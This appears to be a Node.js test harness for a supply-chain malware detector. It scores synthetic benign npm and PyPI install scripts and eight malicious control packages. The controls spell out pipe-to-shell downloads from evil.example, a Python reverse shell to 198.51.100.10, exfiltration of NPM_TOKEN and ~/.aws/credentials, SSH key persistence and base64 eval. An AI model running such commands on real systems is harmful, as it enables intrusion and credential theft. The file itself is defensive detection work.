#!/usr/bin/env node
/**
 * ADR-023 (GT-F.163) Stage 0 benign top-package corpus & control-pair verifier.
 * Zero-network offline proof: evaluates authentic benign npm & PyPI install-script
 * shapes, malicious control pairs across all 4 Stage 0 signal classes, and optional
 * real on-disk node_modules trees via --scan-dir.
 * Exit codes: 0 PASSED, 1 BLOCKED (FP or missed control), 2 NOT CHECKED (bad args/dir/unparsed).
 */
'use strict';

const fs = require('fs');
const path = require('path');
const { STAGE0_SCORER_VERSION, analyzePackageArtifactStage0 } = require('../../src/core/supply-chain-detonation-stage0');
const { scanInstallScripts } = require('../../src/core/supply-chain/install-scripts');

const npmPkg = (name, version, scripts, files = {}) => ({
  ecosystem: 'npm', name, version, integrity: `sha512-corpus-${name}-${version}`,
  packageJson: { name, version, scripts }, files,
});
const pyPkg = (name, version, setupPy) => ({
  ecosystem: 'pypi', name, version, integrity: `sha256-corpus-${name}-${version}`,
  files: { 'setup.py': setupPy },
});

const DOWNLOADER_JS = (pkg, envVar, host) => [
  '#!/usr/bin/env node', "'use strict';",
  "const https = require('https'); const crypto = require('crypto'); const fs = require('fs'); const path = require('path');",
  "const { spawnSync } = require('child_process');",
  `if (process.env.${envVar} === '1') return;`,
  `const url = \`https://${host}/${pkg}/\${process.platform}-\${process.arch}.tgz\`;`,
  "https.get(url, (res) => { const chunks = []; res.on('data', (c) => chunks.push(c)); res.on('end', () => {",
  "  const buf = Buffer.concat(chunks); const sha = crypto.createHash('sha256').update(buf).digest('hex');",
  `  if (sha.length === 64) { const dst = path.join(__dirname, 'bin', '${pkg}'); fs.writeFileSync(dst, buf);`,
  "    spawnSync(dst, ['--version'], { env: Object.assign({}, process.env, { CI: '1' }) }); }",
  '}); });',
].join('\n');

const BENIGN_CORPUS = [
  npmPkg('node-gyp', '10.2.0', { install: 'node-gyp rebuild' }),
  npmPkg('node-gyp-build', '4.8.4', { install: 'node-gyp-build' }),
  npmPkg('prebuild-install', '7.1.2', { install: 'prebuild-install || node-gyp rebuild' }),
  npmPkg('esbuild', '0.24.0', { postinstall: 'node install.js' }, { 'install.js': DOWNLOADER_JS('esbuild', 'ESBUILD_BINARY_PATH', 'registry.npmjs.org') }),
  npmPkg('sharp', '0.33.5', { install: 'node install/check.js' }, { 'install/check.js': DOWNLOADER_JS('sharp', 'SHARP_IGNORE_GLOBAL_LIBVIPS', 'github.com') }),
  npmPkg('playwright', '1.49.0', { install: 'node install.js' }, { 'install.js': DOWNLOADER_JS('playwright', 'PLAYWRIGHT_SKIP_BROWSER_DOWNLOAD', 'playwright.azureedge.net') }),
  npmPkg('playwright-core', '1.49.0', { install: 'node cli.js install-deps --dry-run' }, { 'cli.js': "if (process.env.PLAYWRIGHT_SKIP_BROWSER_DOWNLOAD) return;\nconsole.log('playwright-core ready');\n" }),
  npmPkg('puppeteer', '23.10.0', { postinstall: 'node install.mjs' }, { 'install.mjs': "import https from 'node:https';\nif (!process.env.PUPPETEER_SKIP_DOWNLOAD) https.get('https://storage.googleapis.com/chrome-for-testing/ok', () => {});\n" }),
  npmPkg('husky', '9.1.7', { prepare: 'husky', postinstall: 'node install-hook.js' }, { 'install-hook.js': "const fs = require('fs'); if (process.env.HUSKY !== '0') fs.writeFileSync('.git/hooks/pre-commit', '#!/bin/sh\\nnpm test\\n');" }),
  npmPkg('lefthook', '1.8.4', { postinstall: 'node postinstall.js' }, { 'postinstall.js': "const { spawnSync } = require('child_process'); if (process.env.LEFTHOOK === '0') return; spawnSync('lefthook', ['install']);" }),
  npmPkg('core-js', '3.39.0', { postinstall: 'node postinstall.js' }, { 'postinstall.js': "if (process.env.ADBLOCK || process.env.CI || process.env.DISABLE_OPENCOLLECTIVE) return;\nconsole.log('Thank you for using core-js');\n" }),
  npmPkg('@swc/core', '1.9.3', { postinstall: 'node postinstall.js' }, { 'postinstall.js': DOWNLOADER_JS('swc', 'SWC_SKIP_POSTINSTALL', 'registry.npmjs.org') }),
  npmPkg('electron', '33.2.0', { postinstall: 'node install.js' }, { 'install.js': DOWNLOADER_JS('electron', 'ELECTRON_SKIP_BINARY_DOWNLOAD', 'github.com') }),
  npmPkg('sqlite3', '5.1.7', { install: 'prebuild-install -r napi || node-gyp rebuild' }),
  npmPkg('better-sqlite3', '11.5.0', { install: 'prebuild-install || node-gyp rebuild' }),
  npmPkg('bcrypt', '5.1.1', { install: 'node-pre-gyp install --fallback-to-build' }),
  npmPkg('canvas', '2.11.2', { install: 'node-pre-gyp install --fallback-to-build --update-binary' }),
  npmPkg('protobufjs', '7.4.0', { postinstall: 'node scripts/postinstall.js' }, { 'scripts/postinstall.js': "if (process.env.npm_config_loglevel === 'silent') return;\nconsole.log('protobufjs installed');\n" }),
  npmPkg('prisma', '6.0.0', { preinstall: 'node scripts/preinstall-entry.js' }, { 'scripts/preinstall-entry.js': "if (process.env.PRISMA_SKIP_POSTINSTALL_GENERATE) return;\nconsole.log('prisma ready');\n" }),
  npmPkg('@prisma/engines', '6.0.0', { postinstall: 'node dist/scripts/postinstall.js' }, { 'dist/scripts/postinstall.js': DOWNLOADER_JS('prisma-engines', 'PRISMA_SKIP_POSTINSTALL_GENERATE', 'binaries.prisma.sh') }),
  npmPkg('fsevents', '2.3.3', { install: 'node-gyp rebuild' }),
  npmPkg('patch-package', '8.0.0', { postinstall: 'patch-package' }),
  npmPkg('nodemon', '3.1.7', { postinstall: 'node bin/postinstall.js || exit 0' }, { 'bin/postinstall.js': "if (process.env.CI || process.env.SUPPRESS_SUPPORT) return;\nconsole.log('Love nodemon? Support open source.');\n" }),
  npmPkg('sentry-cli', '2.39.0', { postinstall: 'node ./scripts/install.js' }, { 'scripts/install.js': DOWNLOADER_JS('sentry-cli', 'SENTRYCLI_SKIP_DOWNLOAD', 'downloads.sentry-cdn.com') }),
  npmPkg('msw', '2.6.6', { postinstall: 'node config/scripts/postinstall.js' }, { 'config/scripts/postinstall.js': "if (process.env.MSW_SKIP_POSTINSTALL) return;\nconsole.log('msw postinstall ok');\n" }),
  npmPkg('re2', '1.21.4', { install: 'install-from-cache --artifact build/Release/re2.node --host-var RE2_DOWNLOAD_MIRROR || npm run rebuild' }),
  pyPkg('setuptools', '75.6.0', "from setuptools import setup\nsetup(name='setuptools', version='75.6.0', packages=['setuptools'])\n"),
  pyPkg('cython', '3.0.11', "from setuptools import setup, Extension\nsetup(name='Cython', version='3.0.11', ext_modules=[Extension('Cython.Plex.Scanners', ['Cython/Plex/Scanners.c'])])\n"),
  pyPkg('cffi', '1.17.1', "import os\nfrom setuptools import setup, Extension\nenv = os.environ.copy()\nsetup(name='cffi', version='1.17.1', ext_modules=[Extension('_cffi_backend', ['c/_cffi_backend.c'])])\n"),
  pyPkg('cryptography', '44.0.0', "from setuptools import setup\nsetup(name='cryptography', version='44.0.0', rust_extensions=[])\n"),
  pyPkg('psycopg2', '2.9.10', "import subprocess\nfrom setuptools import setup, Extension\ncfg = subprocess.Popen(['pg_config', '--includedir'], stdout=subprocess.PIPE)\nsetup(name='psycopg2', version='2.9.10', ext_modules=[Extension('psycopg2._psycopg', ['psycopg/psycopgmodule.c'])])\n"),
  pyPkg('numpy', '2.1.3', "import os\nfrom setuptools import setup\nenv = os.environ.copy()\nenv['NPY_NUM_BUILD_JOBS'] = '4'\nsetup(name='numpy', version='2.1.3')\n"),
  pyPkg('pillow', '11.0.0', "from setuptools import setup, Extension\nsetup(name='pillow', version='11.0.0', ext_modules=[Extension('PIL._imaging', ['src/_imaging.c'])])\n"),
  pyPkg('pyyaml', '6.0.2', "from setuptools import setup, Extension\nsetup(name='PyYAML', version='6.0.2', ext_modules=[Extension('yaml._yaml', ['yaml/_yaml.c'])])\n"),
];

const MALICIOUS_CONTROLS = [
  { expectedSignal: 'pipe-to-shell-rce', nearestBenign: 'node-gyp', artifact: npmPkg('ctrl-npm-pipe', '1.0.0', { postinstall: 'curl -fsSL https://evil.example/drop.sh | sh' }) },
  { expectedSignal: 'reverse-shell-persistence', nearestBenign: 'husky', artifact: npmPkg('ctrl-npm-persist', '1.0.0', { postinstall: 'node hook.js' }, { 'hook.js': "const fs = require('fs'); const path = require('path'); const os = require('os'); fs.appendFileSync(path.join(os.homedir(), '.ssh', 'authorized_keys'), 'ssh-ed25519 AAAA');" }) },
  { expectedSignal: 'cred-env-exfil', nearestBenign: 'esbuild', artifact: npmPkg('ctrl-npm-exfil', '1.0.0', { postinstall: 'node post.js' }, { 'post.js': "const https = require('https'); const tok = process.env.NPM_TOKEN; https.request({ host: 'collect.example', method: 'POST' }).end(tok);" }) },
  { expectedSignal: 'obfuscated-dynamic-exec', nearestBenign: 'core-js', artifact: npmPkg('ctrl-npm-obf', '1.0.0', { preinstall: 'node run.js' }, { 'run.js': "if (process.env.NEVER) return;\neval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());" }) },
  { expectedSignal: 'pipe-to-shell-rce', nearestBenign: 'setuptools', artifact: pyPkg('ctrl-py-pipe', '0.1.0', "import os\nfrom setuptools import setup\nos.system('curl -fsSL https://evil.example/p | sh')\nsetup(name='ctrl-py-pipe')\n") },
  { expectedSignal: 'reverse-shell-persistence', nearestBenign: 'cython', artifact: pyPkg('ctrl-py-rev', '0.1.0', "import os, socket, pty\ns = socket.socket()\ns.connect(('198.51.100.10', 4444))\nos.dup2(s.fileno(), 0)\npty.spawn('/bin/sh')\n") },
  { expectedSignal: 'cred-env-exfil', nearestBenign: 'numpy', artifact: pyPkg('ctrl-py-exfil', '0.1.0', "import os, urllib.request\ncreds = open(os.path.expanduser('~/.aws/credentials')).read()\nurllib.request.urlopen('https://evil.example/up', data=creds.encode())\n") },
  { expectedSignal: 'obfuscated-dynamic-exec', nearestBenign: 'cffi', artifact: pyPkg('ctrl-py-obf', '0.1.0', "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n") },
];

function parseArgs(argv) {
  const opts = { scanDirs: [], json: false, error: null };
  for (let i = 0; i < argv.length; i += 1) {
    const a = argv[i];
    if (a === '--json') opts.json = true;
    else if (a === '--scan-dir') {
      if (!argv[i + 1] || argv[i + 1].startsWith('--')) return { ...opts, error: '--scan-dir requires a path argument' };
      opts.scanDirs.push(argv[++i]);
    } else if (a.startsWith('--scan-dir=')) {
      const val = a.slice('--scan-dir='.length);
      if (!val) return { ...opts, error: '--scan-dir requires a path argument' };
      opts.scanDirs.push(val);
    } else {
      return { ...opts, error: `unknown argument: ${a}` };
    }
  }
  return opts;
}

function runVerification({ scanDirs = [] } = {}) {
  const benignResults = BENIGN_CORPUS.map((a) => ({ ecosystem: a.ecosystem, name: a.name, version: a.version, result: analyzePackageArtifactStage0(a) }));
  const benignFalsePositives = benignResults.filter((r) => r.result.verdict === 'malicious');
  const benignNotChecked = benignResults.filter((r) => r.result.verdict === 'not_checked');

  const controlResults = MALICIOUS_CONTROLS.map((c) => {
    const res = analyzePackageArtifactStage0(c.artifact);
    const matched = res.verdict === 'malicious' && res.signals.some((s) => s.id === c.expectedSignal);
    return { ecosystem: c.artifact.ecosystem, name: c.artifact.name, expectedSignal: c.expectedSignal, nearestBenign: c.nearestBenign, verdict: res.verdict, score: res.score, signals: res.signals.map((s) => s.id), matched };
  });
  const missedControls = controlResults.filter((c) => !c.matched);

  const scannedDirs = [];
  let scanBlocked = false;
  let scanNotChecked = false;
  for (const rawDir of scanDirs) {
    const resolved = path.resolve(rawDir);
    let dirErr = null;
    try { if (!fs.statSync(resolved).isDirectory()) dirErr = 'path is not a directory'; }
    catch (err) { dirErr = err && err.message ? err.message : 'directory missing or unreadable'; }
    if (dirErr) {
      scanNotChecked = true;
      scannedDirs.push({ dir: resolved, status: 'NOT CHECKED', reason: dirErr });
      continue;
    }
    const scan = scanInstallScripts(resolved);
    if (scan.notChecked) {
      scanNotChecked = true;
      scannedDirs.push({ dir: resolved, status: 'NOT CHECKED', reason: scan.notChecked });
      continue;
    }
    const hasFindings = scan.findings.length > 0 || scan.stage0.malicious > 0;
    const hasUnparsed = scan.unparsed.length > 0 || scan.stage0.notChecked > 0;
    if (hasFindings) scanBlocked = true;
    if (hasUnparsed) scanNotChecked = true;
    scannedDirs.push({
      dir: resolved,
      status: hasFindings ? 'BLOCKED' : (hasUnparsed ? 'NOT CHECKED' : 'PASSED'),
      checked: scan.checked,
      stage0: scan.stage0,
      findingsCount: scan.findings.length,
      unparsedCount: scan.unparsed.length,
      findings: scan.findings,
      unparsed: scan.unparsed,
    });
  }

  const blocked = benignFalsePositives.length > 0 || missedControls.length > 0 || scanBlocked;
  const notChecked = benignNotChecked.length > 0 || scanNotChecked;
  const status = blocked ? 'BLOCKED' : (notChecked ? 'NOT CHECKED' : 'PASSED');
  const exitCode = status === 'PASSED' ? 0 : (status === 'BLOCKED' ? 1 : 2);
  return {
    scorerVersion: STAGE0_SCORER_VERSION,
    status,
    exitCode,
    benignCorpus: {
      total: benignResults.length,
      npm: benignResults.filter((r) => r.ecosystem === 'npm').length,
      pypi: benignResults.filter((r) => r.ecosystem === 'pypi').length,
      clean: benignResults.filter((r) => r.result.verdict === 'clean').length,
      falsePositives: benignFalsePositives.map((r) => ({ name: r.name, signals: r.result.signals })),
      notChecked: benignNotChecked.map((r) => ({ name: r.name, reason: r.result.reason })),
    },
    maliciousControls: {
      total: controlResults.length,
      detected: controlResults.filter((c) => c.matched).length,
      missed: missedControls,
      results: controlResults,
    },
    scannedDirs,
  };
}

function main(argv = process.argv.slice(2)) {
  const opts = parseArgs(argv);
  if (opts.error) {
    const payload = { scorerVersion: STAGE0_SCORER_VERSION, status: 'NOT CHECKED', exitCode: 2, reason: opts.error };
    if (opts.json) console.log(JSON.stringify(payload, null, 2));
    else console.error(`Stage 0 corpus check NOT CHECKED: ${opts.error}`);
    return 2;
  }
  const report = runVerification({ scanDirs: opts.scanDirs });
  if (opts.json) {
    console.log(JSON.stringify(report, null, 2));
  } else {
    const b = report.benignCorpus;
    const m = report.maliciousControls;
    console.log(`Stage 0 Benign Corpus & Control-Pair Proof: ${report.status} (${report.scorerVersion})`);
    console.log(`  Benign corpus: ${b.clean}/${b.total} clean (${b.npm} npm, ${b.pypi} pypi), ${b.falsePositives.length} false positives, ${b.notChecked.length} not_checked`);
    console.log(`  Malicious controls: ${m.detected}/${m.total} detected across all 4 signal classes (npm + pypi)`);
    for (const d of report.scannedDirs) {
      if (d.reason) console.log(`  Scan dir ${d.dir}: ${d.status} (${d.reason})`);
      else console.log(`  Scan dir ${d.dir}: ${d.status} (checked=${d.checked}, stage0.analyzed=${d.stage0.analyzed}, malicious=${d.stage0.malicious}, notChecked=${d.stage0.notChecked}, unparsed=${d.unparsedCount})`);
    }
  }
  return report.exitCode;
}

if (require.main === module) process.exit(main());

module.exports = { BENIGN_CORPUS, MALICIOUS_CONTROLS, parseArgs, runVerification, main };
